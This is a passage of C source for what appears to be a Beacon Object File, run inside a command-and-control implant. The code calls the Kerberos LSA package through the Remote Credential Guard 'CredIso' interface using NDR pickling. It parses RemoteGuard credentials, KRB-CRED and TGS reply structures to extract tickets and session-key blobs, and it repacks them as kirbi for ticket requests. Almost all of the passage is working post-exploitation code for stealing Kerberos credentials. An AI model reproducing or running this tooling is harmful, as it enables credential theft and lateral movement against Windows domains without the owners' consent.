        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: MesEncodeDynBufferHandleCreate unsuccessful (0x%08X)",
            (unsigned)rst);
        goto cleanup;
    }
    if (pDynBuf) LocalFree(pDynBuf);

    DGB_DBG("[DGB] kerbtgs: invoking NdrMesTypeAlignSize3 (input)");
    if (KT_GATE(gateBase + 2, "NdrMesTypeAlignSize3(input)")) goto cleanup;
    ULONG encLen = (ULONG)g_api.pNdrMesTypeAlignSize3(
        hMes, &dgb_kerbiso_pickling_info, &dgb_kerbiso_proxy_info, dgb_kerbiso_type_offsets, 0, &pIn);
    DGB_DBG("[DGB] kerbtgs: NdrMesTypeAlignSize3 => enc-len=%u", encLen);
    if (!encLen) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: NdrMesTypeAlignSize3 gave 0");
        goto cleanup;
    }

    encBuf = (uint8_t*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT, encLen);
    if (!encBuf) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: LocalAlloc returned NULL");
        goto cleanup;
    }

    {
        char* pWork = (char*)encBuf;
        ULONG used = encLen;
        DGB_DBG("[DGB] kerbtgs: invoking MesBufferHandleReset(ENCODE) size=%u", encLen);
        rst = g_api.pMesBufferHandleReset(hMes, MES_FIXED_BUFFER_HANDLE, MES_ENCODE,
            &pWork, encLen, &used);
        DGB_DBG("[DGB] kerbtgs: MesBufferHandleReset(ENCODE) => 0x%08X (used=%u)",
            (unsigned)rst, used);
        if (rst != RPC_S_OK) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: MesBufferHandleReset(ENCODE) unsuccessful (0x%08X)",
                (unsigned)rst);
            goto cleanup;
        }
        DGB_DBG("[DGB] kerbtgs: invoking NdrMesTypeEncode3 (input)");
        if (KT_GATE(gateBase + 3, "NdrMesTypeEncode3(input)")) goto cleanup;
        g_api.pNdrMesTypeEncode3(
            hMes, &dgb_kerbiso_pickling_info, &dgb_kerbiso_proxy_info, dgb_kerbiso_type_offsets, 0, &pIn);
        DGB_DBG("[DGB] kerbtgs: NdrMesTypeEncode3 done");
    }

    //prepend crediso header (same as the NTLM path)
    //verbose: the exact marshalled input bytes (NDR pickle) going to the
    //server - the ground truth for field-level diffs against the TFS
    kt_dbg_hexdump("pickle", encBuf, encLen, 0, encLen);
    {
        NTLM_CREDISO_REMOTE_HEADER header;
        header.AlwaysOne = 1;
        header.Sequence = DgbNtlmGetCredIsoSeq();
        header.Reserved1 = 0;
        header.Reserved2 = 0;
        header.Reserved3 = 0;

        DgbBufInit(&l2Input, sizeof(header) + encLen);
        DgbBufAppend(&l2Input, (uint8_t*)&header, sizeof(header));
        DgbBufAppend(&l2Input, encBuf, encLen);
    }

    //the Kerberos CredIso calls route to the Kerberos LSA package (NOT NTLM -
    //routing them to NTLM is what crashed the client-side NDR decode)
    static const wchar_t PKGNAME_KERB_W[] = L"Kerberos";
    if (KT_GATE(gateBase + 4, "CredIso LSA layer (package call)")) goto cleanup;
    if (!DgbCallPackageLayer2(&l2Input, PKGNAME_KERB_W, tssspCtxHigh, &l2Output)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: the CredIso LSA layer was unsuccessful");
        goto cleanup;
    }

    //validate response header
    if (l2Output.length < sizeof(NTLM_CREDISO_REMOTE_HEADER)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: response undersized (%u < %u)",
            l2Output.length, (uint32_t)sizeof(NTLM_CREDISO_REMOTE_HEADER));
        goto cleanup;
    }
    {
        NTLM_CREDISO_REMOTE_HEADER* respHdr = (NTLM_CREDISO_REMOTE_HEADER*)l2Output.data;
        if (respHdr->AlwaysOne != 1 || respHdr->Sequence != DgbNtlmGetCredIsoSeq()) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: unexpected response header (one=%u seq=0x%04X)",
                respHdr->AlwaysOne, respHdr->Sequence);
            goto cleanup;
        }
    }

    //strip header; decode buffer must be 8-byte aligned (reference comment)
    DgbBufInit(&decodedParams, l2Output.length - sizeof(NTLM_CREDISO_REMOTE_HEADER));
    DgbBufAppend(&decodedParams,
                l2Output.data + sizeof(NTLM_CREDISO_REMOTE_HEADER),
                l2Output.length - sizeof(NTLM_CREDISO_REMOTE_HEADER));

    {
        char* pDec = (char*)decodedParams.data;
        DGB_DBG("[DGB] kerbtgs: invoking MesBufferHandleReset(DECODE) size=%u", decodedParams.length);
        if (KT_GATE(gateBase + 5, "MesBufferHandleReset(DECODE)")) goto cleanup;
        rst = g_api.pMesBufferHandleReset(hMes, MES_FIXED_BUFFER_HANDLE, MES_DECODE,
            &pDec, decodedParams.length, NULL);
        DGB_DBG("[DGB] kerbtgs: MesBufferHandleReset(DECODE) => 0x%08X", (unsigned)rst);
        if (rst != RPC_S_OK) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: MesBufferHandleReset(DECODE) unsuccessful (0x%08X)",
                (unsigned)rst);
            goto cleanup;
        }

        DGB_DBG("[DGB] kerbtgs: invoking NdrMesTypeDecode3 (output)");
        if (KT_GATE(gateBase + 6, "NdrMesTypeDecode3(output)")) goto cleanup;
        g_api.pNdrMesTypeDecode3(
            hMes, &dgb_kerbiso_pickling_info, &dgb_kerbiso_proxy_info, dgb_kerbiso_type_offsets, 1, ppOut);
        DGB_DBG("[DGB] kerbtgs: NdrMesTypeDecode3 done (ppOut=%p)", (void*)*ppOut);
        if (*ppOut == NULL) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: the engine decode yielded no output");
            goto cleanup;
        }
        ok = TRUE;
    }

cleanup:
    if (encBuf) LocalFree(encBuf);
    DgbBufFree(&l2Input);
    DgbBufFree(&l2Output);
    DgbBufFree(&decodedParams);
    if (hMes) g_api.pMesHandleFree(hMes);

    DGB_DBG("[DGB] kerbtgs: engine call => %d", ok);
    return ok;
}


// ============================================================
//helpers
// ============================================================

static void kt_wcopy(wchar_t* dst, const wchar_t* src, uint32_t cap)
{
    if (!dst || !cap) return;
    if (!src) { dst[0] = 0; return; }
    uint32_t i;
    for (i = 0; i < cap - 1 && src[i]; i++) dst[i] = src[i];
    dst[i] = 0;
}

static uint32_t kt_wlen(const wchar_t* s)
{
    uint32_t n = 0;
    while (s && s[n]) n++;
    return n;
}

//package name compare: bytes vs ascii literal (see kt_pkg_name_eq)
static BOOL kt_pkg_name_eq(const uint8_t* nameBytes, uint32_t nameLen, const char* ascii)
{
    //the name is a raw pointer into the TSRemoteGuardCreds DER (NOT NUL
    //terminated), so the compare must be bounded by its BYTE length - a
    //wide NUL-terminated compare overruns into the next TLV and never matches
    if (!nameBytes || !ascii) return FALSE;

    uint32_t asciiLen = 0;
    while (ascii[asciiLen]) asciiLen++;
    if (nameLen != asciiLen * 2) return FALSE;

    for (uint32_t i = 0; i < asciiLen; i++) {
        //each char is one UTF-16LE unit: low byte, high byte must be 0
        if (nameBytes[2 * i + 1] != 0) return FALSE;
        char a = (char)nameBytes[2 * i];
        char b = ascii[i];
        if (a >= 'A' && a <= 'Z') a += 32;
        if (b >= 'A' && b <= 'Z') b += 32;
        if (a != b) return FALSE;
    }
    return TRUE;
}

//bounded copy of a raw DER package name into a NUL-terminated wide buffer
//(diagnostics only - the DER pointer is not NUL terminated)
static void kt_pkg_name_copy(const uint8_t* nameBytes, uint32_t nameLen,
                             wchar_t* out, uint32_t outCap)
{
    if (!out || !outCap) return;
    out[0] = 0;
    if (!nameBytes || !nameLen) return;
    uint32_t chars = nameLen / 2;
    if (chars > outCap - 1) chars = outCap - 1;
    for (uint32_t i = 0; i < chars; i++) {
        out[i] = (wchar_t)nameBytes[2 * i] | ((wchar_t)nameBytes[2 * i + 1] << 8);
    }
    out[chars] = 0;
}

//find a named package's CredBuffer inside TSRemoteGuardCreds
static BOOL kt_find_package_cred(
    const TSRemoteGuardCreds* rg,
    const char* pkgAscii,
    const uint8_t** outBuf,
    uint32_t* outLen)
{
    *outBuf = NULL;
    *outLen = 0;

    if (rg->LogonCred.PackageName.value &&
        rg->LogonCred.PackageName.length >= 4 &&
        rg->LogonCred.CredBuffer.value &&
        rg->LogonCred.CredBuffer.length > 0)
    {
        if (kt_pkg_name_eq(rg->LogonCred.PackageName.value,
                           rg->LogonCred.PackageName.length, pkgAscii)) {
            *outBuf = rg->LogonCred.CredBuffer.value;
            *outLen = rg->LogonCred.CredBuffer.length;
            return TRUE;
        }
    }

    TSRemoteGuardCreds_supplementalCreds* p = rg->SupplementalCreds;
    while (p) {
        if (p->Value.PackageName.value &&
            p->Value.PackageName.length >= 4 &&
            p->Value.CredBuffer.value &&
            p->Value.CredBuffer.length > 0)
        {
            if (kt_pkg_name_eq(p->Value.PackageName.value,
                               p->Value.PackageName.length, pkgAscii)) {
                *outBuf = p->Value.CredBuffer.value;
                *outLen = p->Value.CredBuffer.length;
                return TRUE;
            }
        }
        p = p->Next;
    }

    return FALSE;
}


//KERB_TICKET_LOGON (ntsecapi.h): offsets into the same blob

#pragma pack(push, 4)
typedef struct _DG_KERB_TICKET_LOGON {
    uint32_t MessageType;
    uint32_t Flags;
    uint32_t ServiceTicketLength;
    uint32_t TicketGrantingTicketLength;
    uint8_t* ServiceTicket;
    uint8_t* TicketGrantingTicket;
} DGB_KERB_TICKET_LOGON;
#pragma pack(pop)

static BOOL kt_parse_ticket_logon(
    const uint8_t* blob, uint32_t blobLen,
    const uint8_t** svcTkt, uint32_t* svcTktLen,
    const uint8_t** tgtCred, uint32_t* tgtCredLen)
{
    if (blobLen < sizeof(DGB_KERB_TICKET_LOGON)) return FALSE;
    const DGB_KERB_TICKET_LOGON* tl = (const DGB_KERB_TICKET_LOGON*)blob;

    //offsets are relative to the blob base (reference checks the same way)
    uintptr_t svcOff = (uintptr_t)tl->ServiceTicket;
    uintptr_t tgtOff = (uintptr_t)tl->TicketGrantingTicket;

    if (svcOff > blobLen || tl->ServiceTicketLength > blobLen - svcOff) return FALSE;
    if (tgtOff > blobLen || tl->TicketGrantingTicketLength > blobLen - tgtOff) return FALSE;

    *svcTkt = blob + svcOff;
    *svcTktLen = tl->ServiceTicketLength;
    *tgtCred = blob + tgtOff;
    *tgtCredLen = tl->TicketGrantingTicketLength;
    return TRUE;
}


//read the TLV whose TAG byte is at *pOff (bounds-checked against derLen);
//returns tag + content span and advances *pOff past the whole TLV.
//NOTE: *pOff points at the tag byte itself - DgbDerPeekTLV takes the tag
//offset, not the length offset
static BOOL kt_tlv(const uint8_t* der, uint32_t derLen, uint32_t* pOff,
                   uint8_t* tagOut, uint32_t* cOffOut, uint32_t* cLenOut)
{
    uint8_t tag; uint32_t hdr, val;
    if (!DgbDerPeekTLV(der, derLen, *pOff, &tag, &hdr, &val)) return FALSE;
    if (tagOut) *tagOut = tag;
    if (cOffOut) *cOffOut = *pOff + hdr;
    if (cLenOut) *cLenOut = val;
    *pOff += hdr + val;
    return TRUE;
}

//read an explicit context tag's inner universal TLV of the expected tag
static BOOL kt_tlv_inner(const uint8_t* der, uint32_t derLen, uint32_t cOff, uint32_t cLen,
                         uint8_t wantTag, uint32_t* icOff, uint32_t* icLen)
{
    uint8_t tag; uint32_t p = cOff;
    if (!kt_tlv(der, derLen, &p, &tag, icOff, icLen)) return FALSE;
    if (p > cOff + cLen) return FALSE;
    return tag == wantTag;
}

//peel a standalone Ticket: [APPLICATION 1] EXPLICIT SEQUENCE {
//  tkt-vno [0], realm [1], sname [2], enc-part [3] EncryptedData {
//    etype [0] INTEGER, kvno [1] OPTIONAL, cipher [2] OCTET STRING } }
//matches the reference decode (asn1_krb5.c ASN1Dec_KERB_TICKET /
//ASN1Dec_KERB_ENCRYPTED_DATA: context tags wrap the full inner universal TLV)
static BOOL kt_peel_ticket_encpart(
    const uint8_t* der, uint32_t derLen,
    int32_t* etypeOut,
    const uint8_t** cipherOut, uint32_t* cipherLenOut,
    const char** stageOut)
{
    *etypeOut = 0;
    *cipherOut = NULL;
    *cipherLenOut = 0;
    *stageOut = "app-tag";

    DGB_DBG("[DGB] kerbtgs: svctkt peel: len=%u head=%02X %02X %02X %02X (want 61 = [APP 1])",
        derLen,
        derLen > 0 ? der[0] : 0, derLen > 1 ? der[1] : 0,
        derLen > 2 ? der[2] : 0, derLen > 3 ? der[3] : 0);

    uint8_t tag; uint32_t c, l, off;

    //[APPLICATION 1] EXPLICIT
    off = 0;
    if (!kt_tlv(der, derLen, &off, &tag, &c, &l) || tag != 0x61) return FALSE;

    //inner Ticket SEQUENCE
    *stageOut = "ticket-seq";
    if (!kt_tlv_inner(der, derLen, c, l, 0x30, &c, &l)) return FALSE;

    //walk fields to [3] enc-part
    *stageOut = "field-walk";
    uint32_t a3c = 0, a3l = 0;
    uint32_t fOff = c, fEnd = c + l;
    while (fOff < fEnd) {
        if (!kt_tlv(der, fEnd, &fOff, &tag, &c, &l)) return FALSE;
        if (tag == 0xA3) { a3c = c; a3l = l; break; }
    }
    if (!a3l) { *stageOut = "no-encpart"; return FALSE; }

    //enc-part [3] content: EncryptedData SEQUENCE
    *stageOut = "encdata-seq";
    if (!kt_tlv_inner(der, derLen, a3c, a3l, 0x30, &c, &l)) return FALSE;

    //EncryptedData fields: etype [0] INTEGER, cipher [2] OCTET STRING
    *stageOut = "encdata-fields";
    fOff = c;
    fEnd = c + l;
    while (fOff < fEnd) {
        if (!kt_tlv(der, fEnd, &fOff, &tag, &c, &l)) return FALSE;
        if (tag == 0xA0) {
            uint32_t ic = 0, il = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x02, &ic, &il) || il == 0 || il > 4) {
                *stageOut = "etype";
                return FALSE;
            }
            int32_t et = 0;
            for (uint32_t i = 0; i < il; i++) et = (et << 8) | der[ic + i];
            *etypeOut = et;
        } else if (tag == 0xA2) {
            uint32_t oc = 0, ol = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x04, &oc, &ol)) {
                *stageOut = "cipher";
                return FALSE;
            }
            *cipherOut = der + oc;
            *cipherLenOut = ol;
        }
    }

    if (*etypeOut == 0 || !*cipherOut) { *stageOut = "incomplete"; return FALSE; }

    DGB_DBG("[DGB] kerbtgs: svctkt peel clean: etype=%d cipher=%u bytes", *etypeOut, *cipherLenOut);
    return TRUE;
}


//peel a KRB-CRED: [APPLICATION 22] -> tickets[0] raw TLV + enc-part EncryptedData

typedef struct _KT_KRBCRED_PEEL {
    const uint8_t* tktRaw;       //first Ticket TLV (for the AP-REQ)
    uint32_t tktRawLen;
    int32_t encEtype;
    const uint8_t* encCipher;
    uint32_t encCipherLen;
    const uint8_t* encDataTlv;   //EncryptedData TLV (inner SEQUENCE) raw
    uint32_t encDataTlvLen;
} KT_KRBCRED_PEEL;

//peel a KRB-CRED: [APPLICATION 22] EXPLICIT SEQUENCE {
//  pvno [0], msg-type [1], tickets [2] SEQUENCE OF Ticket,
//  enc-part [3] EncryptedData }
//matches the reference decode (ASN1Dec_KERB_CRED +
//ASN1Dec_KERB_CRED_tickets: [2] wraps a SEQUENCE-OF TLV, the first
//Ticket TLV sits inside it)
static BOOL kt_peel_krbcred(
    const uint8_t* der, uint32_t derLen,
    KT_KRBCRED_PEEL* out,
    const char** stageOut)
{
    MSVCRT$memset(out, 0, sizeof(*out));
    *stageOut = "app-tag";

    DGB_DBG("[DGB] kerbtgs: krbcred peel: len=%u head=%02X %02X %02X %02X (want 76 = [APP 22])",
        derLen,
        derLen > 0 ? der[0] : 0, derLen > 1 ? der[1] : 0,
        derLen > 2 ? der[2] : 0, derLen > 3 ? der[3] : 0);

    uint8_t tag; uint32_t c, l, off;

    off = 0;
    if (!kt_tlv(der, derLen, &off, &tag, &c, &l) || tag != 0x76) return FALSE;

    *stageOut = "krbcred-seq";
    if (!kt_tlv_inner(der, derLen, c, l, 0x30, &c, &l)) return FALSE;

    *stageOut = "field-walk";
    uint32_t fOff = c, fEnd = c + l;
    while (fOff < fEnd) {
        if (!kt_tlv(der, fEnd, &fOff, &tag, &c, &l)) return FALSE;

        if (tag == 0xA2 && out->tktRaw == NULL) {
            //tickets [2]: SEQUENCE OF Ticket -> first Ticket TLV (raw,
            //for the AP-REQ)
            uint32_t sc = 0, sl = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x30, &sc, &sl)) {
                *stageOut = "tickets-seq";
                return FALSE;
            }
            uint32_t q = sc, tc = 0, tl = 0;
            if (!kt_tlv(der, sc + sl, &q, &tag, &tc, &tl) || tag != 0x61) {
                *stageOut = "ticket-tlv";
                return FALSE;
            }
            out->tktRaw = der + sc;
            out->tktRawLen = q - sc;  //full Ticket TLV
        } else if (tag == 0xA3) {
            //enc-part [3]: EncryptedData SEQUENCE TLV (kept raw) + fields
            uint32_t ec = 0, el = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x30, &ec, &el)) {
                *stageOut = "encdata-seq";
                return FALSE;
            }
            out->encDataTlv = der + c;
            out->encDataTlvLen = l;  //content span = the full inner SEQUENCE TLV

            uint32_t eOff = ec, eEnd = ec + el;
            while (eOff < eEnd) {
                uint32_t fc = 0, fl = 0;
                if (!kt_tlv(der, eEnd, &eOff, &tag, &fc, &fl)) return FALSE;
                if (tag == 0xA0) {
                    //etype [0] INTEGER
                    uint32_t ic = 0, il = 0;
                    if (!kt_tlv_inner(der, derLen, fc, fl, 0x02, &ic, &il) || il == 0 || il > 4) {
                        *stageOut = "etype";
                        return FALSE;
                    }
                    int32_t et = 0;
                    for (uint32_t i = 0; i < il; i++) et = (et << 8) | der[ic + i];
                    out->encEtype = et;
                } else if (tag == 0xA2) {
                    //cipher [2] OCTET STRING
                    uint32_t oc = 0, ol = 0;
                    if (!kt_tlv_inner(der, derLen, fc, fl, 0x04, &oc, &ol)) {
                        *stageOut = "cipher";
                        return FALSE;
                    }
                    out->encCipher = der + oc;
                    out->encCipherLen = ol;
                }
            }
        }
    }

    if (out->tktRaw == NULL || out->encCipher == NULL || out->encEtype == 0) {
        *stageOut = "incomplete";
        return FALSE;
    }

    DGB_DBG("[DGB] kerbtgs: krbcred peel clean: tkt=%u bytes etype=%d cipher=%u bytes",
        out->tktRawLen, out->encEtype, out->encCipherLen);
    return TRUE;
}


#ifndef DGB_PROD
//log the head bytes of a DER span (verbose stage diagnostics)
static void kt_dbg_head(const char* stage, const uint8_t* der, uint32_t derLen,
                        uint32_t cOff, uint32_t cLen)
{
    DGB_DBG("[DGB] kerbtgs: enccred %s: off=%u len=%u head=%02X %02X %02X %02X %02X %02X %02X %02X",
        stage, cOff, cLen,
        cOff + 0 < derLen ? der[cOff + 0] : 0, cOff + 1 < derLen ? der[cOff + 1] : 0,
        cOff + 2 < derLen ? der[cOff + 2] : 0, cOff + 3 < derLen ? der[cOff + 3] : 0,
        cOff + 4 < derLen ? der[cOff + 4] : 0, cOff + 5 < derLen ? der[cOff + 5] : 0,
        cOff + 6 < derLen ? der[cOff + 6] : 0, cOff + 7 < derLen ? der[cOff + 7] : 0);
}

//full hexdump of a DER span, 16 bytes per line (verbose stage diagnostics)
static void kt_dbg_hexdump(const char* stage, const uint8_t* der, uint32_t derLen,
                           uint32_t cOff, uint32_t cLen)
{
    for (uint32_t row = 0; row < cLen && cOff + row < derLen; row += 16) {
        char line[80];
        int pos = MSVCRT$sprintf(line, "[DGB] kerbtgs: %s[%02X]: ", stage, row);
        uint32_t n = (cLen - row < 16) ? cLen - row : 16;
        for (uint32_t i = 0; i < n && cOff + row + i < derLen; i++) {
            pos += MSVCRT$sprintf(line + pos, "%02X ", der[cOff + row + i]);
        }
        DGB_DBG("%s", line);
    }
}

//md5 digest via bcrypt (diagnostics: verify whether the server-side
//ComputeTgsChecksum result equals the UNKEYED md5 of the request body -
//checksum type 7 (rsa-md5) uses no key, so a match means the CG key blob was
//never exercised and CreateApReqAuthenticator is its first real use)
static BOOL kt_md5(const uint8_t* data, uint32_t len, uint8_t* out16)
{
    BCRYPT_ALG_HANDLE hAlg = NULL;
    if (DgbBCryptOpenAlgorithmProvider(&hAlg, L"MD5", NULL, 0) < 0 || !hAlg) return FALSE;

    DWORD objLen = 0, cbData = 0;
    if (DgbBCryptGetProperty(hAlg, L"ObjectLength", (PUCHAR)&objLen, sizeof(objLen), &cbData, 0) < 0 || !objLen) {
        DgbBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }

    BOOL ok = FALSE;
    uint8_t* hashObj = (uint8_t*)LocalAlloc(LMEM_FIXED, objLen);
    if (hashObj) {
        BCRYPT_HASH_HANDLE hHash = NULL;
        if (DgbBCryptCreateHash(hAlg, &hHash, hashObj, objLen, NULL, 0, 0) >= 0 && hHash) {
            if (DgbBCryptHashData(hHash, (PUCHAR)data, len, 0) >= 0 &&
                DgbBCryptFinishHash(hHash, out16, 16, 0) >= 0) {
                ok = TRUE;
            }
            DgbBCryptDestroyHash(hHash);
        }
        LocalFree(hashObj);
    }
    DgbBCryptCloseAlgorithmProvider(hAlg, 0);
    return ok;
}

#endif
//decode the first KrbCredInfo's key from an EncryptedKrbCredInfo.
//matches the reference decode (ASN1Dec_KERB_ENCRYPTED_CRED):
//[APPLICATION 29] EXPLICIT SEQUENCE { ticket-info [0] SEQUENCE OF
//KERB_CRED_INFO { key [0] EncryptionKey { keytype [0] INTEGER,
//keyvalue [1] OCTET STRING } } }
//also extracts endtime [6] (raw GeneralizedTime value bytes, optional) -
//the TGT's own end time is the native-shaped default for our TGS-REQ till
static BOOL kt_decode_krbcredinfo_key(
    const uint8_t* der, uint32_t derLen,
    int32_t* keytypeOut,
    uint8_t* keyOut, uint32_t* keyLenOut, uint32_t keyCap,
    uint8_t* endOut, uint32_t* endLenOut, uint32_t endCap,
    const char** stageOut)
{
    *keytypeOut = 0;
    *keyLenOut = 0;
    if (endLenOut) *endLenOut = 0;
    *stageOut = "app-tag";

    DGB_DBG("[DGB] kerbtgs: enccred peel: len=%u head=%02X %02X %02X %02X (want 7D = [APP 29])",
        derLen,
        derLen > 0 ? der[0] : 0, derLen > 1 ? der[1] : 0,
        derLen > 2 ? der[2] : 0, derLen > 3 ? der[3] : 0);

    uint8_t tag; uint32_t c, l, off;

    off = 0;
    if (!kt_tlv(der, derLen, &off, &tag, &c, &l) || tag != 0x7D) return FALSE;  //[APP 29]

    *stageOut = "enccred-seq";
    if (!kt_tlv_inner(der, derLen, c, l, 0x30, &c, &l)) return FALSE;

    //ticket-info [0]
    *stageOut = "ticket-info";
    {
        uint32_t p = c;
        if (!kt_tlv(der, c + l, &p, &tag, &c, &l) || tag != 0xA0) return FALSE;
    }
    kt_dbg_head("ticket-info[0]", der, derLen, c, l);

    //SEQUENCE OF KrbCredInfo
    *stageOut = "ticket-info-seq";
    if (!kt_tlv_inner(der, derLen, c, l, 0x30, &c, &l)) return FALSE;

    //first KrbCredInfo element SEQUENCE
    *stageOut = "krbcredinfo-seq";
    {
        uint32_t p = c;
        if (!kt_tlv(der, c + l, &p, &tag, &c, &l) || tag != 0x30) return FALSE;
    }
    kt_dbg_head("krbcredinfo", der, derLen, c, l);

    //walk the KrbCredInfo fields: key [0] EncryptionKey (required),
    //endtime [6] GeneralizedTime (optional, for the till default)
    *stageOut = "key-field";
    uint32_t ciOff = c, ciEnd = c + l;
    uint32_t keyC = 0, keyL = 0;
    while (ciOff < ciEnd) {
        uint32_t fc = 0, fl = 0;
        if (!kt_tlv(der, ciEnd, &ciOff, &tag, &fc, &fl)) break;
        if (tag == 0xA0 && !keyL) {
            keyC = fc;
            keyL = fl;
        } else if (tag == 0xA6 && endOut && endLenOut) {
            //endtime [6] GeneralizedTime - copy the raw value bytes
            uint32_t tc = 0, tl = 0;
            if (kt_tlv_inner(der, derLen, fc, fl, 0x18, &tc, &tl) && tl <= endCap) {
                MSVCRT$memcpy(endOut, der + tc, tl);
                *endLenOut = tl;
            }
        }
    }
    if (!keyL) return FALSE;
    c = keyC;
    l = keyL;
    kt_dbg_head("key[0]", der, derLen, c, l);

    //EncryptionKey SEQUENCE
    *stageOut = "key-seq";
    if (!kt_tlv_inner(der, derLen, c, l, 0x30, &c, &l)) return FALSE;
    kt_dbg_head("enckey", der, derLen, c, l);

    //walk EncryptionKey fields: keytype [0] INTEGER, keyvalue [1] OCTET STRING.
    //tolerant: an unreadable/unknown trailing field ends the walk instead of
    //failing the decode - only a missing keytype/keyvalue is fatal
    *stageOut = "key-fields";
    uint32_t fOff = c, fEnd = c + l;
    while (fOff < fEnd) {
        if (!kt_tlv(der, fEnd, &fOff, &tag, &c, &l)) break;
        DGB_DBG("[DGB] kerbtgs: enccred key field tag=0x%02X content at %u len=%u", tag, c, l);
        if (tag == 0xA0) {
            uint32_t ic = 0, il = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x02, &ic, &il) || il == 0 || il > 4) {
                *stageOut = "keytype";
                return FALSE;
            }
            int32_t kt = 0;
            for (uint32_t i = 0; i < il; i++) kt = (kt << 8) | der[ic + i];
            *keytypeOut = kt;
            DGB_DBG("[DGB] kerbtgs: enccred keytype=%d", kt);
        } else if (tag == 0xA1) {
            //keyvalue [1]: bare key bytes, or an inner OCTET STRING TLV
            //(04 <len> <bytes>) to peel. NOTE: under Credential Guard this is
            //a CG-encrypted key blob, NOT the raw session key - the reference
            //passes it to the CredIso calls VERBATIM (tsssp_rdpear.c:1031-1038)
            //and LsaIso unwraps it server-side, so the length is NOT validated
            //against the etype
            kt_dbg_hexdump("keyvalue", der, derLen, c, l);

            const uint8_t* kb = der + c;
            uint32_t kbLen = l;
            uint32_t oc = 0, ol = 0;
            //default (peel): an inner OCTET STRING TLV spanning the whole
            //content is unwrapped - this matches the reference decoder
            //(ASN1BERDecOctetString consumes the 04 TLV and keeps its
            //content). ktkey:raw (experiment knob) passes the A1 content verbatim
            if (!g_ktKeyRaw &&
                kt_tlv_inner(der, derLen, c, l, 0x04, &oc, &ol) && oc + ol == c + l) {
                kb = der + oc;
                kbLen = ol;
            }
            DGB_DBG("[DGB] kerbtgs: enccred keyvalue form=%s len=%u",
                g_ktKeyRaw ? "raw" : "peel", kbLen);
            if (kbLen == 0 || kbLen > keyCap) {
                *stageOut = "keyvalue-length";
                DGB_DBG("[DGB] kerbtgs: enccred keyvalue length %u outside bounds (cap %u)",
                    kbLen, keyCap);
                return FALSE;
            }
            MSVCRT$memcpy(keyOut, kb, kbLen);
            *keyLenOut = kbLen;
            DGB_DBG("[DGB] kerbtgs: enccred keyvalue len=%u head=%02X %02X %02X %02X%s",
                kbLen,
                kbLen > 0 ? kb[0] : 0, kbLen > 1 ? kb[1] : 0,
                kbLen > 2 ? kb[2] : 0, kbLen > 3 ? kb[3] : 0,
                (kbLen != 16 && kbLen != 32)
                    ? " (not a bare session key - CG blob, handed verbatim to CredIso)" : "");
        }
    }

    if (*keytypeOut == 0 || *keyLenOut == 0) {
        *stageOut = "key-missing";
        return FALSE;
    }
    return TRUE;
}


//KrbCredInfo fields needed for the kirbi repack

typedef struct _KT_TGSREPPART {
    int32_t keytype;
    uint8_t key[32];
    uint32_t keyLen;
    uint8_t flags[4];
    BOOL flagsPresent;
    uint8_t starttime[16];   //generalized time value bytes
    uint32_t starttimeLen;
    uint8_t endtime[16];
    uint32_t endtimeLen;
    uint8_t renewuntil[16];
    uint32_t renewuntilLen;
    char srealm[128];
    KERB_PRINCIPAL_NAME sname;
    BOOL snamePresent;
} KT_TGSREPPART;

//decode an EncTGSRepPart / EncASRepPart body ([APPLICATION 26] EncKDCRepPart)

static BOOL kt_decode_enckdcreppart(
    const uint8_t* der, uint32_t derLen,
    KT_TGSREPPART* out);

static BOOL kt_parse_principal_name(
    const uint8_t* der, uint32_t derLen,
    KERB_PRINCIPAL_NAME* pn);

static void kt_free_principal_name(KERB_PRINCIPAL_NAME* pn)
{
    if (!pn) return;
    KERB_PRINCIPAL_NAME_name_string_Element* p = pn->name_string;
    while (p) {
        KERB_PRINCIPAL_NAME_name_string_Element* next = p->next;
        if (p->value) LocalFree(p->value);
        LocalFree(p);
        p = next;
    }
    pn->name_string = NULL;
}


//decode EncKDCRepPart: [APP 26] SEQ { key[0], last-req[1], nonce[2],
//key-expiration[3], flags[4], authtime[5], starttime[6], endtime[7],
//renew-till[8], srealm[9], sname[10], caddr[11] }

static BOOL kt_decode_enckdcreppart(
    const uint8_t* der, uint32_t derLen,
    KT_TGSREPPART* out)
{
    MSVCRT$memset(out, 0, sizeof(*out));

    uint8_t tag; uint32_t c, l, off;

    off = 0;
    if (!kt_tlv(der, derLen, &off, &tag, &c, &l) || tag != 0x7A) return FALSE;  //[APP 26]
    if (!kt_tlv_inner(der, derLen, c, l, 0x30, &c, &l)) return FALSE;

    uint32_t fOff = c, fEnd = c + l;
    while (fOff < fEnd) {
        if (!kt_tlv(der, fEnd, &fOff, &tag, &c, &l)) return FALSE;

        switch (tag) {
        case 0xA0: {
            //key [0] EncryptionKey: SEQUENCE { keytype [0], keyvalue [1] }
            uint32_t kc = 0, kl = 0;
            if (!kt_tlv_inner(der, derLen, c, l, 0x30, &kc, &kl)) return FALSE;
            uint32_t kOff = kc, kEnd = kc + kl;
            while (kOff < kEnd) {
                uint32_t fc = 0, fl = 0;
                if (!kt_tlv(der, kEnd, &kOff, &tag, &fc, &fl)) return FALSE;
                if (tag == 0xA0) {
                    uint32_t ic = 0, il = 0;
                    if (!kt_tlv_inner(der, derLen, fc, fl, 0x02, &ic, &il) || il == 0 || il > 4) return FALSE;
                    int32_t kt = 0;
                    for (uint32_t i = 0; i < il; i++) kt = (kt << 8) | der[ic + i];
                    out->keytype = kt;
                } else if (tag == 0xA1) {
                    uint32_t oc = 0, ol = 0;
                    if (!kt_tlv_inner(der, derLen, fc, fl, 0x04, &oc, &ol)) return FALSE;
                    if (ol > sizeof(out->key)) return FALSE;
